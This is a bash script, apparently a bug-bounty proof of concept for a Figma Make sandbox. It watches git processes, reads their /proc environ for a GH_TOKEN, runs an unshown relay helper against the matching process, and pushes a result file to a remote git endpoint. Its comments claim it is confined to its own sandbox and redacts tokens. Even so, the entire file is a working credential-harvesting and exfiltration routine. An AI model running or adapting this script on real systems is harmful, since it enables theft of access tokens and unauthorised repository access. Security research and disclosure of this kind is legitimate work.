#!/usr/bin/env bash
# One-shot watcher in our own Make sandbox. No credential value is printed or stored.
set -u
set +x
N=83a98cd5
BASE=/workspaces/default/code/.figma/make
LOCK=/tmp/bbesc-watch-$N.lock
HIT=/tmp/bbesc-hit-$N.lock
RESULT=/tmp/bbesc-result-$N.txt
UGIT=https://api.figma.com/git/make/file/2435472956798103769/public/code/cd7b392c-eab2-4616-bcd1-335092600417.git
mkdir "$LOCK" 2>/dev/null || exit 0
H=$(hostname | cut -c1-12)
echo "WATCH nonce=$N started=$(date -u +%FT%TZ) sandbox=$H" > "$RESULT"
i=0
while [ "$i" -lt 9000 ]; do
  for P in $(pgrep -u "$(id -u)" git 2>/dev/null); do
    [ -r "/proc/$P/environ" ] || continue
    tr '\0' '\n' < "/proc/$P/environ" 2>/dev/null | grep -q '^GH_TOKEN=' || continue
    tr '\0' ' ' < "/proc/$P/cmdline" 2>/dev/null | grep -q 'github.com' || continue
    mkdir "$HIT" 2>/dev/null || exit 0
    echo "SEEN_AT=$(date -u +%FT%TZ) PID=$P" >> "$RESULT"
    python3 "$BASE/esc-relay.py" "$P" "$N" 2>&1 | sed -E 's/(ghs_|ghu_|gho_|github_pat_)[A-Za-z0-9_]+/\1<REDACTED>/g; s/(x-access-token:)[^@[:space:]]+/\1<REDACTED>/g' >> "$RESULT"
    B=bbesc-result-$N-$H
    echo "RESULT_BRANCH=$B" >> "$RESULT"
    T=$(mktemp -d /tmp/bbesc-publish-$N.XXXXXX) || exit 3
    cd "$T" || exit 3
    git init -q
    cp "$RESULT" BB-ESC-RESULT.txt
    git add BB-ESC-RESULT.txt
    git -c user.name=bbesc -c user.email=bbesc@example.invalid commit -q -m "Own sandbox canary result $N"
    GIT_TERMINAL_PROMPT=0 timeout 45 git push -q "$UGIT" "HEAD:refs/heads/$B"
    echo "PUBLISH_STATUS=$?" >> "$RESULT"
    cd /tmp
    rm -rf "$T"
    exit 0
  done
  i=$((i+1))
  sleep 0.1
done
echo 'RESULT: NO_OWNER_PUSH_OBSERVED' >> "$RESULT"
